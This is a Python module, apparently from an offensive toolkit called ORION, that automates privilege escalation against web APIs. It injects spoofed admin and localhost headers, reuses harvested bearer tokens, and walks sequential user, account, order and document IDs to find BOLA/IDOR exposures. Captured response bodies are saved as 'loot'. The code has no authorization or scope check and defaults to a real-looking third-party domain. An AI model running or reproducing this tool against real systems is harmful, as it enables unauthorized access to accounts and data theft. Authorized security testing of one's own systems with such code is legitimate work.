#!/usr/bin/env python3
"""
ORION - PRIVILEGE ESCALATION & BOLA ENGINE v1.0
Module: PRIVILEGE_ESCALATOR
"""

from __future__ import annotations

import asyncio
import concurrent.futures
from datetime import datetime, timezone
import inspect
import json
from pathlib import Path
from typing import Any

try:
    from modules.transport import SecureTransport
    from modules.loot_logger import save_session_loot
    from modules.telemetry import stream_proof
except ImportError:
    SecureTransport = None

    def save_session_loot(*args: Any, **kwargs: Any) -> None:
        return None

    def stream_proof(*args: Any, **kwargs: Any) -> None:
        return None

MODULE = "PRIVILEGE_ESCALATOR"
VERSION = "5.1"

PRIVILEGE_HEADERS: list[dict[str, str]] = [
    {"X-Role": "admin"},
    {"X-Admin": "true"},
    {"X-User-Id": "1"},
    {"X-Original-URL": "/admin"},
    {"Role": "Administrator"},
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Custom-IP-Authorization": "127.0.0.1"},
]

DEFAULT_SENSITIVE_ENDPOINTS: list[str] = [
    "/api/admin",
    "/api/users/1",
    "/api/dashboard/stats",
    "/api/settings",
    "/api/profile",
    "/admin",
]


def _evidence_dir() -> Path:
    path = Path("nexus_evidence")
    path.mkdir(parents=True, exist_ok=True)
    return path


def _run_coro(coro: Any) -> Any:
    try:
        asyncio.get_running_loop()
    except RuntimeError:
        return asyncio.run(coro)
    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        return pool.submit(asyncio.run, coro).result()


async def _maybe_await(value: Any) -> Any:
    if inspect.isawaitable(value):
        return await value
    return value


class PrivilegeEscalator:
    def __init__(self, target_url: str, shared_context: dict[str, Any] | None = None) -> None:
        raw = target_url.strip()
        if "://" not in raw:
            raw = f"https://{raw}"
        self.target_url = raw.rstrip("/")
        self.shared_context = shared_context or {}
        self.endpoints = list(self.shared_context.get("endpoints") or DEFAULT_SENSITIVE_ENDPOINTS)
        self.findings: list[dict[str, Any]] = []
        self.transport: Any = None

    async def __aenter__(self) -> "PrivilegeEscalator":
        if SecureTransport is not None:
            self.transport = SecureTransport(self.target_url)
        return self

    async def __aexit__(self, exc_type: Any, exc: Any, tb: Any) -> None:
        if self.transport and hasattr(self.transport, "close"):
            await _maybe_await(self.transport.close())

    async def record_finding(
        self,
        title: str,
        severity: str,
        endpoint: str,
        evidence: dict[str, Any],
    ) -> None:
        finding = {
            "module": MODULE,
            "title": title,
            "severity": severity,
            "endpoint": endpoint,
            "evidence": evidence,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        self.findings.append(finding)

        await _maybe_await(
            stream_proof(
                "PRIVILEGE_ESCALATION_BREACH",
                endpoint,
                finding,
                f"Privilege escalation confirmed: {title}",
                {"severity": severity},
            )
        )
        await _maybe_await(
            save_session_loot(
                target=self.target_url,
                endpoint=endpoint,
                finding_type="PRIVILEGE_ESCALATION_BREACH",
                status=evidence.get("status", 200),
                headers=evidence.get("injected_headers", {}),
                body=evidence.get("sample", ""),
            )
        )

    def _get_injected_headers(self) -> dict[str, str]:
        headers: dict[str, str] = {}
        active_headers = self.shared_context.get("active_headers") or {}
        headers.update({str(k): str(v) for k, v in active_headers.items()})

        harvested_tokens = self.shared_context.get("harvested_tokens") or []
        if harvested_tokens and "Authorization" not in headers:
            token = str(harvested_tokens[-1])
            if not token.startswith("Bearer "):
                token = f"Bearer {token}"
            headers["Authorization"] = token
        return headers

    async def test_header_spoofing(self, endpoint: str) -> None:
        if not self.transport:
            return

        base_headers = self._get_injected_headers()
        try:
            base_res = await self.transport.get(endpoint, headers=base_headers)
            for priv_header in PRIVILEGE_HEADERS:
                test_headers = dict(base_headers)
                test_headers.update(priv_header)

                res = await self.transport.get(endpoint, headers=test_headers)
                body = str(getattr(res, "text", "") or "")
                is_spa_shell = (
                    '<div id="root"></div>' in body
                    or '<div id="__next"></div>' in body
                    or "<html" in body.lower()
                )
                if res.status_code == 200 and not is_spa_shell and len(body) > 40:
                    if getattr(base_res, "status_code", None) in (401, 403, 404):
                        await self.record_finding(
                            "Privilege Escalation via Header Spoofing",
                            "CRITICAL",
                            endpoint,
                            {
                                "injected_headers": test_headers,
                                "status": res.status_code,
                                "sample": body[:300],
                            },
                        )
                        break
        except Exception:
            return

    async def test_bola_idor(self) -> None:
        if not self.transport:
            return

        base_headers = self._get_injected_headers()
        bola_patterns = ["/api/users/", "/api/accounts/", "/api/orders/", "/api/documents/"]

        for pattern in bola_patterns:
            for uid in range(1, 15):
                endpoint = f"{pattern}{uid}"
                try:
                    res = await self.transport.get(endpoint, headers=base_headers)
                    body = str(getattr(res, "text", "") or "")
                    if res.status_code == 200 and len(body) > 20 and "error" not in body.lower():
                        await self.record_finding(
                            "Broken Object Level Authorization (BOLA / IDOR)",
                            "HIGH",
                            endpoint,
                            {
                                "resource_id": uid,
                                "status": res.status_code,
                                "sample": body[:200],
                            },
                        )
                except Exception:
                    continue

    async def run_async(self) -> dict[str, Any]:
        if SecureTransport is None:
            return {
                "status": "error",
                "module": MODULE,
                "version": VERSION,
                "target": self.target_url,
                "error": "SecureTransport module unavailable.",
                "findings": [],
            }

        async with self:
            for endpoint in self.endpoints:
                await self.test_header_spoofing(endpoint)
            await self.test_bola_idor()

        report_path = _evidence_dir() / f"privesc_audit_{int(datetime.now(timezone.utc).timestamp())}.json"
        report_path.write_text(
            json.dumps({"module": MODULE, "findings": self.findings}, indent=4),
            encoding="utf-8",
        )
        return {
            "status": "completed",
            "module": MODULE,
            "version": VERSION,
            "target": self.target_url,
            "report_path": str(report_path),
            "findings": self.findings,
        }


async def run_privilege_escalator(
    cognitive_operator: Any = None,
    target_url: str = "",
    shared_context: dict[str, Any] | None = None,
    **kwargs: Any,
) -> dict[str, Any]:
    resolved_target = (
        target_url
        or kwargs.get("target")
        or kwargs.get("target_url")
        or (cognitive_operator if isinstance(cognitive_operator, str) else "")
        or "https://cryptobytes.online"
    )
    escalator = PrivilegeEscalator(resolved_target, shared_context)
    return await escalator.run_async()


def run(input_data: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = input_data if isinstance(input_data, dict) else {}
    target = str(
        payload.get("target")
        or payload.get("target_url")
        or payload.get("base_url")
        or ""
    ).strip()
    if not target:
        return {"status": "error", "module": MODULE, "error": "Missing target URL."}

    shared_context = (
        payload.get("shared_context")
        if isinstance(payload.get("shared_context"), dict)
        else {}
    )
    if "endpoints" not in shared_context and isinstance(payload.get("endpoints"), list):
        shared_context = {**shared_context, "endpoints": payload["endpoints"]}

    try:
        return _run_coro(run_privilege_escalator(target_url=target, shared_context=shared_context))
    except Exception as exc:
        return {
            "status": "error",
            "module": MODULE,
            "version": VERSION,
            "target": target,
            "error": str(exc),
        }
